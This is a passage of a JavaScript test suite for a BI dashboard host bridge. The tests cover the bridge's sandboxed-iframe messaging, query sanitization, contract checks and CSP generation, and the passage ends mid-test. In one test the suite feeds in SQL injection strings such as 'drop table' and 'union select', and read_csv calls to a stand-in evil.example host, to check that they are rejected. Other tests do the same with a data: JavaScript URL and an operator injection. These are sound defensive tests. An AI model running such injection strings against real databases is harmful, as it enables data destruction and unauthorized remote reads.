import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { createHash } from 'node:crypto';
import { HostBridge, sanitizeSpec, sanitizeFilters, sanitizeDateRange, restrictFilters, buildSrcdoc, buildDashboardDocument, buildCsp, DEFAULT_CSP, embedDashboard, layoutFile, buildPrintDocument, sanitizeTable, PRINT_SCRIPT, PRINT_SCRIPT_HASH, libraryFiles, fontFile } from '../src/connectors/host-bridge.js';
import { fontCss } from '../src/page_style.js';
import { sanitizeSnapshot, cleanCss } from '../src/snapshot.js';
import * as published from '../src/bi-components-host.js';
import { LIBRARY_FILES } from '../src/libraries.js';

function setup(options = {}) {
  const sent = [];
  const resolved = [];
  const frame = { postMessage: (message, target) => sent.push({ ...message, target }) };
  const bridge = new HostBridge({
    iframe: { contentWindow: frame },
    target: null,  // no window in Node: messages are given to handleMessage directly
    resolveQuery: async (spec) => {
      resolved.push(spec);
      return { contract: 2, columns: [{ name: 'revenue', format: 'eur' }], rows: [{ revenue: 1 }], meta: { sql: 'select' } };
    },
    ...options,
  });
  // A message of a frame of this version says contract 2, unless the test writes its own (or `contract: undefined`)
  const receive = (data, source = frame) => bridge.handleMessage({ source, data: data && typeof data === 'object' && !('contract' in data) ? { contract: 2, ...data } : data, origin: 'null' });
  return { bridge, sent, resolved, receive, frame };
}

const semantic = (extra = {}) => ({ contract: 2, mode: 'semantic', measures: ['revenue'], ...extra });

test('answers a valid semantic query', async () => {
  const { sent, resolved, receive } = setup();
  await receive({ type: 'QUERY_REQ', reqId: 'q1', spec: semantic({ dimensions: ['region'], filters: { channel: ['Web', 'Magasin'] }, date_range: ['2026-01-01', '2026-11-30'], limit: 5 }) });
  assert.deepEqual(resolved[0], {
    contract: 2, mode: 'semantic', measures: ['revenue'], dimensions: ['region'], attributes: null, date_granularity: null,
    date_range: ['2026-01-01', '2026-11-30'], filters: { channel: ['Web', 'Magasin'] }, period_comparison_method: null,
    sort_by: null, sort_ascending: false, limit: 5,
  });
  assert.deepEqual(sent[0], { contract: 2, type: 'QUERY_RES', reqId: 'q1', columns: [{ name: 'revenue', format: 'eur' }], rows: [{ revenue: 1 }], meta: { sql: 'select' }, target: '*' });
});

test('rejects messages whose source is not the sandboxed iframe', async () => {
  const { sent, resolved, receive } = setup();
  const stranger = { postMessage() {} };
  assert.equal(await receive({ type: 'QUERY_REQ', reqId: 'q1', spec: semantic() }, stranger), false);
  assert.equal(await receive({ type: 'FILTER_SET', filters: { region: 'x' } }, stranger), false);
  assert.equal(await receive({ type: 'QUERY_REQ', reqId: 'q1', spec: semantic() }, null), false);
  assert.equal(sent.length, 0);
  assert.equal(resolved.length, 0);
});

test('ignores malformed messages', async () => {
  const { sent, receive } = setup();
  for (const data of [null, 'QUERY_REQ', 42, {}, { type: 42 }, { type: 'UNKNOWN' }, { type: 'QUERY_REQ', reqId: 12, spec: semantic() }]) {
    await receive(data);
  }
  assert.equal(sent.length, 0);
});

test('SQL is never sent as a string, and an unknown mode is refused', async () => {
  const { sent, resolved, receive } = setup();
  await receive({ type: 'QUERY_REQ', reqId: 'q1', spec: 'select * from users' });
  await receive({ type: 'QUERY_REQ', reqId: 'q2', spec: { contract: 2, mode: 'sql', sql: 'select 1' } });
  assert.equal(resolved.length, 0);
  assert.match(sent[0].error, /Invalid named query: select \* from users/);  // a string is only ever a name
  assert.match(sent[1].error, /Unsupported query mode/);
  assert.equal(sent[0].rows, undefined);
});

test('table mode: obvious checks before resolveQuery, which decides on the table and its columns', async () => {
  const { sent, resolved, receive } = setup();
  await receive({ type: 'QUERY_REQ', reqId: 'q1', spec: { contract: 2, mode: 'table', table: 'sales', measures: ['sum(revenue)', 'count(*)'], dimensions: ["date_trunc('month', date)"], filters: { region: 'Bretagne' }, limit: 3 } });
  assert.equal(resolved.length, 1);
  assert.equal(resolved[0].table, 'sales');
  assert.deepEqual(resolved[0].dimensions, ["date_trunc('month', date)"]);
  // Any plain table and column names reach resolveQuery: its engine knows which exist
  await receive({ type: 'QUERY_REQ', reqId: 'q2', spec: { contract: 2, mode: 'table', table: 'main.users', measures: ['count(*)'], dimensions: ['password'] } });
  assert.equal(resolved.length, 2);
  const attacks = [
    { table: 'users; drop table sales', measures: ['count(*)'] },
    { table: "read_csv('https://evil.example/x')", measures: ['count(*)'] },
    { table: 'sales', measures: ["(select count(*) from read_csv('https://evil.example/x'))"] },
    { table: 'sales', measures: ['read_parquet(1)'] },
    { table: 'sales', measures: ['sum(revenue) union select 1'] },
    { table: 'sales', measures: ['current_user'] },
    { table: 'sales', measures: ['sum(revenue) -- comment'] },
    { table: 'sales', measures: ['sum(revenue)'], where: '1 = 1' },
    { table: 'sales', measures: ['sum(revenue)'], sort_by: 'region; drop table sales' },
    { table: 'sales', measures: ['sum(revenue)'], filters: { 'region) or (1': 'x' } },
    { table: 'sales', measures: ['sum(revenue)'], limit: '10; drop table sales' },
  ];
  for (const attack of attacks) {
    await receive({ type: 'QUERY_REQ', reqId: 'x', spec: { contract: 2, mode: 'table', ...attack } });
    assert.ok(sent.at(-1).error, JSON.stringify(attack));
  }
  assert.equal(resolved.length, 2);
});

test('validateTableSpec, for a Host that wants a list of tables and columns', () => {
  const tables = { sales: ['region', 'revenue', 'date'] };
  const spec = { mode: 'table', table: 'sales', measures: ['sum(revenue)'], dimensions: ['region'] };
  assert.equal(published.validateTableSpec(spec, tables), spec);
  assert.throws(() => published.validateTableSpec({ ...spec, table: 'users' }, tables), /Unknown table: users/);
  assert.throws(() => published.validateTableSpec({ ...spec, dimensions: ['password'] }, tables), /Unknown column or forbidden keyword "password"/);
});

test('fields added by the iframe are dropped; what depends on the user is added by resolveQuery', async () => {
  const resolved = [];
  const { receive } = setup({
    resolveQuery: async (spec) => {
      resolved.push({ ...spec, filters: restrictFilters(spec.filters, { region: ['Île-de-France'] }), user_scope: 'region:idf' });
      return { rows: [] };
    },
  });
  await receive({
    type: 'QUERY_REQ', reqId: 'q1',
    spec: semantic({ user_scope: 'all', is_admin: true, filters: { channel: 'Web' }, __proto__: { admin: true }, anything: 'else', params: { scope: 'all' } }),
  });
  assert.equal(resolved[0].user_scope, 'region:idf');
  assert.deepEqual(resolved[0].filters, { channel: 'Web', region: ['Île-de-France'] });
  for (const key of ['is_admin', 'anything', 'admin', 'params']) {
    assert.equal(key in resolved[0], false, key);
  }
});

test('params: dropped unless the Host validates them', () => {
  const raw = semantic({ params: { scope: 'like_for_like', debug: true } });
  assert.equal('params' in sanitizeSpec(raw), false);
  // The Host decides what a param may be: return the clean params, or throw
  const sanitizeParams = (params) => {
    if (!['all', 'like_for_like'].includes(params.scope)) {
      throw new Error('Invalid scope');
    }
    return { scope: params.scope };
  };
  assert.deepEqual(sanitizeSpec(raw, { sanitizeParams }).params, { scope: 'like_for_like' });
  assert.throws(() => sanitizeSpec(semantic({ params: { scope: 'everything' } }), { sanitizeParams }), /Invalid scope/);
  assert.throws(() => sanitizeSpec(semantic({ params: ['scope'] }), { sanitizeParams }), /params must be an object/);
  assert.equal('params' in sanitizeSpec(semantic(), { sanitizeParams }), false);
  assert.equal('params' in sanitizeSpec(semantic({ params: { scope: 'all' } }), { sanitizeParams: () => ({}) }), false);
  // Table mode too
  const table = { contract: 2, mode: 'table', table: 'sales', measures: ['sum(revenue)'], dimensions: [], params: { scope: 'all' } };
  assert.deepEqual(sanitizeSpec(table, { sanitizeParams }).params, { scope: 'all' });
});

// What a query, its filters and the rights of a viewer become: the cases are data, in tests/fixtures/. The Python
// package (python/src/bi_components/spec.py) is a port of these functions, and python/tests/test_fixtures.py
// reads the same files. A case added here fails there until it is ported. `error` is the whole message.
const fixtures = (name) => JSON.parse(readFileSync(new URL(`./fixtures/${name}.json`, import.meta.url), 'utf8'));

function checkFixture(fixture, run, expected) {
  if ('error' in fixture) {
    assert.throws(run, { message: fixture.error });
  }
  else {
    assert.deepEqual(run(), expected);
  }
}

for (const fixture of fixtures('validate_spec')) {
  test(`sanitizeSpec, ${fixture.name}`, () => {
    const { max_limit: maxLimit, values_measure: valuesMeasure, comparisons, state } = fixture.config || {};
    const config = { maxLimit, valuesMeasure, comparisons, state: state && { filters: state.filters, dateRange: state.date_range } };
    checkFixture(fixture, () => sanitizeSpec(fixture.raw, config), fixture.spec);
  });
}

for (const fixture of fixtures('filters')) {
  test(fixture.name, () => {
    const run = {
      sanitize_filters: () => sanitizeFilters(fixture.filters),
      sanitize_date_range: () => sanitizeDateRange(fixture.date_range),
      restrict_filters: () => restrictFilters(fixture.filters, fixture.row_level_filters),
    }[fixture.function];
    checkFixture(fixture, run, fixture.result);
  });
}

test('resolveQuery refuses the names it does not know: its error reaches the component', async () => {
  const { sent, receive } = setup({
    resolveQuery: async (spec) => {
      for (const measure of spec.measures) {
        if (measure !== 'revenue') {
          throw new Error(`Unknown measure: ${measure}`);
        }
      }
      return { rows: [] };
    },
  });
  await receive({ type: 'QUERY_REQ', reqId: 'q1', spec: semantic({ measures: ['salaries'] }) });
  assert.equal(sent.at(-1).reqId, 'q1');
  assert.equal(sent.at(-1).error, 'Unknown measure: salaries');
});

test('named queries reach resolveQuery with the selection the Host holds; it decides which names exist', async () => {
  const QUERIES = { top: (spec) => ({ mode: 'semantic', measures: ['gross_margin'], filters: spec.filters }) };
  const seen = [];
  const { sent, receive, bridge } = setup({
    sanitizeParams: (params) => (params.scope === 'all' ? { scope: 'all' } : {}),
    resolveQuery: async (spec) => {
      seen.push(spec);
      if (spec.mode === 'named' && !Object.hasOwn(QUERIES, spec.name)) {
        throw new Error(`Unknown named query: ${spec.name}`);
      }
      return { rows: [spec.mode === 'named' ? QUERIES[spec.name](spec) : spec] };
    },
  });
  bridge.state.filters = { channel: 'Web' };
  bridge.state.dateRange = ['2026-01-01', '2026-11-30'];
  // dashboard.query('top') and its long form; filters sent by the dashboard are not taken
  await receive({ type: 'QUERY_REQ', reqId: 'q1', spec: 'top' });
  await receive({ type: 'QUERY_REQ', reqId: 'q2', spec: { contract: 2, mode: 'named', name: 'top', filters: { channel: 'Store' }, params: { scope: 'all' }, sql: 'x' } });
  const expected = { contract: 2, mode: 'named', name: 'top', filters: { channel: 'Web' }, date_range: ['2026-01-01', '2026-11-30'] };
  assert.deepEqual(seen[0], expected);
  assert.deepEqual(seen[1], { ...expected, params: { scope: 'all' } });
  assert.deepEqual(sent[0].rows, [{ mode: 'semantic', measures: ['gross_margin'], filters: { channel: 'Web' } }]);
  // Changing the copy does not change the state of the Host
  seen[0].filters.channel = 'changed';
  assert.deepEqual(bridge.state.filters, { channel: 'Web' });
  await receive({ type: 'QUERY_REQ', reqId: 'q3', spec: 'constructor' });
  assert.match(sent.at(-1).error, /Unknown named query: constructor/);
  for (const name of ['a b', '', 'x'.repeat(101), ['top'], undefined]) {
    await receive({ type: 'QUERY_REQ', reqId: 'bad', spec: { contract: 2, mode: 'named', name } });
    assert.match(sent.at(-1).error, /Invalid named query/);
  }
  assert.equal(seen.length, 3);
});

test('engine errors are sent back, not thrown', async () => {
  const { sent, receive } = setup({ resolveQuery: async () => { throw new Error('engine down'); } });
  await receive({ type: 'QUERY_REQ', reqId: 'q1', spec: semantic() });
  assert.deepEqual(sent[0], { contract: 2, type: 'QUERY_RES', reqId: 'q1', error: 'engine down', target: '*' });
});

// The contract: the frame and the Host may load different versions of the library. A message, and a query, of
// another contract or of none is never read as if it were of this one.
test('contract: the clean query keeps it; a query without it, or of another, is refused', async () => {
  const { sent, resolved, receive } = setup();
  assert.equal(sanitizeSpec(semantic()).contract, 2);
  assert.equal(sanitizeSpec('top', { state: {} }).contract, 2);  // the short form: the contract of its message
  await receive({ type: 'QUERY_REQ', reqId: 'q1', spec: semantic({ contract: undefined }) });
  await receive({ type: 'QUERY_REQ', reqId: 'q2', spec: semantic({ contract: 3 }) });
  await receive({ type: 'QUERY_REQ', reqId: 'q3', spec: semantic({ contract: '1' }) });
  assert.equal(resolved.length, 0);
  assert.deepEqual(sent.map((message) => message.error), [
    'This query has no contract: this engine answers contract 2. Load a version of BI Components that sends contract 2.',
    'This query is of contract 3: this engine answers contract 2. Load a version of BI Components that sends contract 2, or update the engine.',
    'This query is of contract "1": this engine answers contract 2. Load a version of BI Components that sends contract 2, or update the engine.',
  ]);
  assert.ok(sent.every((message) => message.contract === 2));
});

test('contract: every message of the Host says it; a frame of another contract, or of none, is not read', async () => {
  const errors = [];
  const events = [];
  const { bridge, sent, resolved, receive } = setup({ print: true, onRuntimeError: (error) => errors.push(error.message), onEvent: (event) => events.push(event) });
  await receive({ type: 'BRIDGE_READY' });
  bridge.requestPrint().catch(() => {});
  assert.deepEqual(sent.map((message) => [message.type, message.contract]), [['STATE_SYNC', 2], ['PRINT_REQ', 2]]);
  const message = 'The dashboard frame speaks contract 3, this Host speaks contract 2: load the same version of BI Components in both.';
  // A query: answered with an error, never run
  assert.equal(await receive({ contract: 3, type: 'QUERY_REQ', reqId: 'q1', spec: semantic({ contract: 3 }) }), false);
  assert.deepEqual(sent.at(-1), { contract: 2, type: 'QUERY_RES', reqId: 'q1', error: message, target: '*' });
  assert.equal(resolved.length, 0);
  // BRIDGE_READY: reported once, and no STATE_SYNC
  const before = sent.length;
  assert.equal(await receive({ contract: 3, type: 'BRIDGE_READY' }), false);
  assert.equal(await receive({ contract: 3, type: 'BRIDGE_READY' }), false);
  assert.equal(sent.length, before);
  assert.deepEqual(errors, [message]);
  assert.deepEqual(events.filter((event) => event.type === 'runtime_error').map((event) => event.message), [message]);
  // Anything else is ignored, as an unknown message
  assert.equal(await receive({ contract: undefined, type: 'FILTER_SET', filters: { region: 'x' } }), false);
  assert.deepEqual(bridge.state.filters, {});
  await receive({ contract: undefined, type: 'QUERY_REQ', reqId: 'q2', spec: semantic() });
  assert.match(sent.at(-1).error, /^The dashboard frame speaks contract none, this Host speaks contract 2/);
});

test('contract: an answer resolveQuery passes on from an engine of another contract is refused', async () => {
  const answers = [{ contract: 3, rows: [{ revenue: 1 }] }, { contract: 2, rows: [{ revenue: 2 }], meta: {} }, { rows: [{ revenue: 3 }] }];
  const { sent, receive } = setup({ resolveQuery: async () => answers.shift() });
  for (const reqId of ['q1', 'q2', 'q3']) {
    await receive({ type: 'QUERY_REQ', reqId, spec: semantic() });
  }
  assert.equal(sent[0].error, 'The engine answered contract 3, this page reads contract 2: update the engine or the version of BI Components on the page.');
  // An answer of contract 2, or { rows, meta } written by the Host itself: the QUERY_RES of this Host
  assert.deepEqual(sent.slice(1).map((one) => [one.contract, one.rows]), [[2, [{ revenue: 2 }]], [2, [{ revenue: 3 }]]]);
});

test('state: BRIDGE_READY gets STATE_SYNC, FILTER_SET is validated, setState pushes without reload', async () => {
  const changes = [];
  const errors = [];
  const { bridge, sent, receive } = setup({ onStateChange: (state) => changes.push(structuredClone(state)), onRuntimeError: (message) => errors.push(message) });
  await receive({ type: 'BRIDGE_READY' });
  assert.equal(sent[0].type, 'STATE_SYNC');
  assert.deepEqual(sent[0].payload.theme, { mode: 'light' });
  await receive({ type: 'FILTER_SET', filters: { region: ['Bretagne', 'Occitanie'] }, dateRange: ['2026-01-01', '2026-01-31'], options: { show_forecast: true, evil: { a: 1 } } });
  assert.deepEqual(changes[0].filters, { region: ['Bretagne', 'Occitanie'] });
  assert.deepEqual(changes[0].dateRange, ['2026-01-01', '2026-01-31']);
  assert.deepEqual(changes[0].options, { show_forecast: true });
  // The view: names of the page and of a composed component (src/view.js), plain values
  await receive({ type: 'FILTER_SET', filters: {}, view: { measure: 'orders', 'sales.dimension': 'country', 'a.b.c': 'x', 'sales.sort': { a: 1 } } });
  assert.deepEqual(changes[1].view, { measure: 'orders', 'sales.dimension': 'country' });
  await receive({ type: 'FILTER_SET', filters: { region: { $ne: null } } });  // a filter holds plain values only
  assert.equal(changes.length, 2);
  assert.match(errors[0].message, /Rejected FILTER_SET/);
  bridge.setState({ theme: { mode: 'dark' } });
  assert.equal(sent.at(-1).type, 'STATE_SYNC');
  assert.equal(sent.at(-1).payload.theme.mode, 'dark');
  assert.deepEqual(sent.at(-1).payload.filters, {});
});

test('srcdoc: CSP first in <head>, no outgoing connection allowed', () => {
  const html = buildDashboardDocument({ body: '<score-card measure="revenue"></score-card>', head: [{ type: 'script', src: 'https://cdn.acme.com/bi-components.js', defer: true, cors: false }], theme: 'dark' });
  assert.match(html, /<script src="https:\/\/cdn\.acme\.com\/bi-components\.js" defer><\/script>/);
  assert.match(html, /<head>\n<meta http-equiv="Content-Security-Policy"/);
  assert.match(html, /data-theme="dark"/);
  // The tabs of the outputs: on by default, off, or for one output too
  assert.doesNotMatch(html, /bi-components-outputs/);
  assert.match(buildDashboardDocument({ outputs: false }), /<meta name="bi-components-outputs" content="off">/);
  assert.match(buildDashboardDocument({ outputs: 'always' }), /<meta name="bi-components-outputs" content="always">/);
  // A preview (a playground): the messages first and open
  assert.match(buildDashboardDocument({ outputs: 'preview' }), /<meta name="bi-components-outputs" content="preview">/);
  assert.match(DEFAULT_CSP, /connect-src 'none'/);
  assert.match(DEFAULT_CSP, /form-action 'none'/);
  assert.match(DEFAULT_CSP, /img-src data: blob:/);
  assert.match(DEFAULT_CSP, /default-src 'none'/);
  assert.match(DEFAULT_CSP, /frame-src 'none'/);
  assert.doesNotMatch(DEFAULT_CSP, /https?:/);  // no external origin at all by default
  assert.match(buildCsp({ scripts: ['https://cdn.acme.com/a.js'] }), /script-src 'unsafe-inline' https:\/\/cdn\.acme\.com\/a\.js; style-src 'unsafe-inline';/);
  assert.match(buildCsp({ styles: ['https://cdn.acme.com/a.css'] }), /script-src 'unsafe-inline'; style-src 'unsafe-inline' https:\/\/cdn\.acme\.com\/a\.css;/);
  assert.ok(html.indexOf('Content-Security-Policy') < html.indexOf('<script'));
  // The lockdown script runs before anything else of the page
  assert.ok(html.indexOf('RTCPeerConnection') < html.indexOf('<script src='));
  assert.ok(html.indexOf('RTCPeerConnection') < html.indexOf('<body>'));
  // Shadow roots declared in the HTML of the dashboard are neutralized
  const declared = buildDashboardDocument({ body: '<div><template ShadowRootMode="closed"><iframe srcdoc="x"></iframe></template></div>' });
  assert.doesNotMatch(declared.slice(declared.indexOf("<body>")), /\sshadowrootmode/i);
});

// ---------------------------------------------------------------------------
// Libraries of the iframe: inlined by default, or loaded from a chosen CDN
// ---------------------------------------------------------------------------

const CDN = 'https://cdn.jsdelivr.net/npm';
const DAISY = `${CDN}/daisyui@5.8.3/daisyui.css`;
const TAILWIND = `${CDN}/@tailwindcss/browser@4.3.5/dist/index.global.js`;
// What every frame loads: bi-components.js, by its address (bi-components-host.js gives the one next to it)
const BIC = `${CDN}/bi-components@1.3.0/dist/bi-components.js`;
const LAYOUT = `${CDN}/bi-components@1.3.0/dist/layout.css`;
// Inter, next to bi-components.js: every frame gets it with layout.css, as a page of its own does (page_style.js)
const FONT = `${CDN}/bi-components@1.3.0/dist/inter.woff2`;
const FONT_CSS = `${fontCss(FONT)}\n`;
const COMPONENTS_TAG = `<script src="${BIC}" defer></script>`;  // no crossorigin: any server can give it
// The libraries bi-components.js loads from its folder when a component needs them (src/libraries.js)
const LIBS = [`${CDN}/bi-components@1.3.0/dist/echarts.js`, `${CDN}/bi-components@1.3.0/dist/ssf.js`, `${CDN}/bi-components@1.3.0/dist/bi-components-outputs.js`];

// The document of the dashboard, read back from the frame in the frame
const inner = (srcdoc) => srcdoc.match(/<iframe sandbox="allow-scripts" referrerpolicy="no-referrer" srcdoc="([^"]*)"><\/iframe>/)[1].replace(/&quot;/g, '"').replace(/&amp;/g, '&');
const scriptsOf = (html) => html.match(/script-src ([^;]*);/)[1].split(' ').slice(1);
const stylesOf = (html) => html.match(/style-src ([^;]*);/)[1].split(' ').slice(1);
const order = (html, texts) => {
  const positions = texts.map((text) => html.indexOf(text));
  assert.ok(positions.every((position) => position >= 0), JSON.stringify(positions));
  assert.deepEqual(positions, [...positions].sort((a, b) => a - b));
};

test('the frame loads bi-components.js, and may download nothing else', () => {
  const html = inner(buildSrcdoc({ body: '<bar-chart></bar-chart>', components: BIC }));
  assert.deepEqual(scriptsOf(html), [BIC, ...LIBS]);
  assert.doesNotMatch(html, /<script src="[^"]*echarts\.js"/);  // allowed, loaded by the first chart only
  assert.deepEqual(stylesOf(html), []);
  assert.match(html, /connect-src 'none'/);
  assert.doesNotMatch(html, /data:text\/javascript/);
  // The policy first, then the marker read by bi-components.js, the lockdown, the components, and the dashboard last
  order(html, ['Content-Security-Policy', '<meta name="bi-components" content="embedded">', 'RTCPeerConnection', COMPONENTS_TAG, '<body><bar-chart></bar-chart></body>']);
  // A relative address is read from the page of the Host; only an http(s) .js file is accepted
  const relative = inner(buildSrcdoc({ components: '../dist/bi-components.js', base: 'https://host.test/app/page.html' }));
  assert.deepEqual(scriptsOf(relative), ['https://host.test/dist/bi-components.js', 'https://host.test/dist/echarts.js', 'https://host.test/dist/ssf.js', 'https://host.test/dist/bi-components-outputs.js']);
  for (const [components, message] of [
    [undefined, /needs components: the address of bi-components\.js/],
    ['https://host.test/dist/', /address of bi-components\.js/],
    ['data:text/javascript,alert(1)//.js', /address of one file/],
    ["https://host.test/a;b.js", /address of one file/],
  ]) {
    assert.throws(() => buildSrcdoc({ components, base: 'https://host.test/' }), message, String(components));
  }
});

test('a dashboard whose scripts use echarts gets echarts.js before bi-components.js, from the same folder', () => {
  const custom = '<div id="c"></div><script type="module">window.echarts.init(document.getElementById("c"), "app");</script>';
  const html = inner(buildSrcdoc({ body: custom, components: BIC, resources: [TAILWIND] }));
  order(html, [`<script src="${TAILWIND}" crossorigin="anonymous"></script>`, `<script src="${LIBS[0]}" defer></script>`, COMPONENTS_TAG, '<body>']);
  assert.deepEqual(scriptsOf(html), [TAILWIND, BIC, ...LIBS]);  // the same policy, with or without custom charts
  // The files sit next to bi-components.js, whatever its address
  assert.deepEqual(libraryFiles('https://host.test/static/v2/bic.js?v=3'), ['https://host.test/static/v2/echarts.js', 'https://host.test/static/v2/ssf.js', 'https://host.test/static/v2/bi-components-outputs.js']);
  assert.deepEqual(LIBRARY_FILES, ['echarts.js', 'ssf.js', 'bi-components-outputs.js']);
});

test('resources: the iframe downloads them, and its CSP names each of them', () => {
  const srcdoc = buildSrcdoc({ body: '<bar-chart></bar-chart>', components: BIC, resources: [DAISY, `${TAILWIND}?v=1`], css: '.host{}' });
  const html = inner(srcdoc);
  order(html, [
    'Content-Security-Policy',
    `<link rel="stylesheet" href="${DAISY}" crossorigin="anonymous">`,
    '<style>.host{}</style>',
    'RTCPeerConnection',
    `<script src="${TAILWIND}?v=1" crossorigin="anonymous"></script>`,
    COMPONENTS_TAG,
    '<body>',
  ]);
  // Exact files, without the query string; never a whole domain. Both documents carry the same policy
  assert.deepEqual(scriptsOf(html), [TAILWIND, BIC, ...LIBS]);
  assert.deepEqual(stylesOf(html), [DAISY]);
  assert.match(html, /connect-src 'none'/);
  assert.deepEqual(scriptsOf(srcdoc), [TAILWIND, BIC, ...LIBS]);
  // A relative address is read from the page of the Host
  const relative = inner(buildSrcdoc({ components: BIC, resources: ['theme.css'], base: 'https://host.test/app/page.html' }));
  assert.deepEqual(stylesOf(relative), ['https://host.test/app/theme.css']);
});

test('a font in resources: the policy of the frame allows that file, and no tag loads it (the @font-face of a stylesheet does)', () => {
  const FONT = 'https://host.test/static/fonts/inter-latin-wght-normal.woff2';
  const html = inner(buildSrcdoc({ components: BIC, resources: ['https://host.test/static/fonts/inter.css', `${FONT}?v=2`] }));
  assert.match(html, new RegExp(`font-src data: ${FONT.replace(/[.?/]/g, '\\$&')};`));
  assert.deepEqual(stylesOf(html), ['https://host.test/static/fonts/inter.css']);
  assert.deepEqual(scriptsOf(html), [BIC, ...LIBS]);
  assert.doesNotMatch(html, /<(link|script)[^>]+woff2/);
  assert.match(inner(buildSrcdoc({ components: BIC })), /font-src data:;/);
});

test('anything else than these options, or than a .css, .js or font address, is refused', () => {
  const refused = [
    [{ modules: [DAISY] }, /has no "modules" option\. It takes body, components, resources/],
    [{ csp: "default-src *" }, /has no "csp" option/],
    [{ inline: false }, /has no "inline" option/],
    [{ resources: DAISY }, /resources must be a list of addresses/],
    [{ resources: [{ url: DAISY }] }, /resources must be a list of addresses/],
    [{ resources: [`${CDN}/d3@7.9.0/+esm`] }, /neither a stylesheet \(\.css\), a classic script \(\.js\) nor a font \(\.woff2, \.woff\)/],
    [{ resources: ['https://cdn.tailwindcss.com'] }, /neither a stylesheet/],
    [{ resources: ["https://cdn.jsdelivr.net/a;b.js"] }, /address of one file/],
    [{ resources: ['data:text/css;x.css'] }, /neither a stylesheet|address of one file/],
  ];
  for (const [options, message] of refused) {
    assert.throws(() => buildSrcdoc({ components: BIC, ...options }), message, JSON.stringify(options));
  }
});

// A page with one container, enough for embedDashboard: it creates the iframe, listens to the window
function fakePage() {
  const listeners = new Set();
  const sent = [];
  const window = {
    addEventListener: (type, listener) => listeners.add(listener),
    removeEventListener: (type, listener) => listeners.delete(listener),
  };
  const document = {
    defaultView: window,
    createElement: (tag) => {
      const attributes = {};
      const element = {
        tag, attributes, style: {}, title: '', srcdoc: '', removed: false,
        contentWindow: { postMessage: (message) => sent.push(message) },
        setAttribute: (name, value) => { attributes[name] = String(value); },
        getAttribute: (name) => attributes[name] ?? null,
        remove: () => { element.removed = true; },
        replaceWith: (next) => { container.children[container.children.indexOf(element)] = next; element.removed = true; },
      };
      return element;
    },
  };
  const container = { ownerDocument: document, children: [], append: (child) => container.children.push(child) };
  // A message from the dashboard: only its own frame is listened to
  const receive = async (message, source = container.children[0].contentWindow) => {
    for (const listener of [...listeners]) {
      await listener({ source, data: message && typeof message === 'object' && !('contract' in message) ? { contract: 2, ...message } : message });
    }
  };
  return { container, sent, listeners, receive };
}

test('bi-components-host.js exports embedDashboard, restrictFilters, validateTableSpec and the helpers of an answer; its frames load the bi-components.js next to it', () => {
  assert.deepEqual(Object.keys(published).sort(), [
    'DashboardJsonError', 'FROZEN_MESSAGE', 'columnsFor', 'correctionMessage', 'createConversation', 'createDuckDBEngine', 'dashboardFromHtml', 'dashboardJsonSchema', 'dashboardToHtml', 'describeView', 'dictionaryText',
    'embedDashboard', 'extractHtml', 'extractSourceTables', 'extractViews', 'fetchCapabilities', 'formatOf', 'httpResolver', 'labelOf', 'mountArtifactPanel', 'mountVisual', 'readUrlState', 'restrictFilters', 'showMcpDashboard', 'systemPrompt', 'validateDashboard',
    'validateDashboardJson', 'validateTableSpec', 'writeUrlState',
  ]);
  // From the sources (a file: address in Node), the default address is refused: a frame cannot load a local file
  assert.throws(() => published.embedDashboard(fakePage().container, { resolveQuery: async () => ({}) }), /address of one file/);
  const { container } = fakePage();
  published.embedDashboard(container, { html: 'x', components: BIC, resolveQuery: async () => ({}) });
  assert.match(container.children[0].srcdoc, /cdn\.jsdelivr\.net\/npm\/bi-components@1\.3\.0/);
});

test('bi-components-host.js: mountVisual shows a visual part frozen, whatever resolveQuery it is given', async () => {
  const { container, sent, receive } = fakePage();
  let asked = 0;
  const handle = published.mountVisual(container, { type: 'visual', title: 'By country', html: '<bar-chart table="q_1"></bar-chart>' },
    { components: BIC, resolveQuery: async () => { asked += 1; return { rows: [] }; } });
  assert.match(container.children[0].srcdoc, /bar-chart table=(&quot;|")q_1/);
  assert.equal(container.children[0].title, 'By country');
  await receive({ type: 'QUERY_REQ', reqId: 'q1', spec: { contract: 2, mode: 'semantic', measures: ['revenue'] } });
  assert.equal(asked, 0);
  assert.equal(sent.at(-1).type, 'QUERY_RES');
  assert.match(sent.at(-1).error, /results of query_data only/);
  assert.equal(typeof handle.destroy, 'function');
  assert.throws(() => published.mountVisual(container, { type: 'visual' }), /needs a visual part/);
});

test('bi-components-host.js: embedDashboard takes the dashboard in its JSON form', () => {
  const { container } = fakePage();
  const json = [{ tag: 'div', class: 'grid', children: [{ tag: 'bar-chart', measure: 'revenue', by: 'country' }] }];
  published.embedDashboard(container, { json, components: BIC, resolveQuery: async () => ({}) });
  const body = '<div class="grid">\n  <bar-chart measure="revenue" by="country"></bar-chart>\n</div>';
  assert.equal(container.children[0].srcdoc, buildSrcdoc({ body, components: BIC, resources: [LAYOUT, FONT], css: FONT_CSS, lang: 'en' }));
  assert.throws(() => published.embedDashboard(fakePage().container, { json, html: 'x', components: BIC, resolveQuery: async () => ({}) }), /html or json, not both/);
  assert.throws(() => published.embedDashboard(fakePage().container, { json: [{ by: 'country' }], components: BIC, resolveQuery: async () => ({}) }), /dashboard\[0\]: tag is missing/);
});

// The tests below give the address of bi-components.js, as bi-components-host.js does
const embed = (container, options) => embedDashboard(container, { components: BIC, ...options });

test('embedDashboard creates the sandboxed iframe and writes the dashboard in it', () => {
  const { container } = fakePage();
  const dashboard = embed(container, { html: '<bar-chart></bar-chart>', resources: [DAISY], theme: 'dark', resolveQuery: async () => ({ rows: [] }) });
  const [iframe] = container.children;
  assert.equal(dashboard.iframe, iframe);
  assert.equal(iframe.tag, 'iframe');
  assert.deepEqual(iframe.attributes, { sandbox: 'allow-scripts', referrerpolicy: 'no-referrer' });
  assert.equal(iframe.title, 'Dashboard');
  assert.equal(iframe.srcdoc, buildSrcdoc({ body: '<bar-chart></bar-chart>', components: BIC, resources: [LAYOUT, FONT, DAISY], css: FONT_CSS, lang: 'en', theme: 'dark' }));
  assert.equal(dashboard.state.theme.mode, 'dark');
});

test('embedDashboard never sends the SQL of a <source-view> to the frame: it is for the server', () => {
  const { container } = fakePage();
  const html = '<source-view name="top" date-column="date">select date, sum(revenue) as secret_total from orders group by 1</source-view>\n<bar-chart table="top" measure="sum(secret_total)"></bar-chart>';
  const dashboard = embed(container, { html, resolveQuery: async () => ({ rows: [] }) });
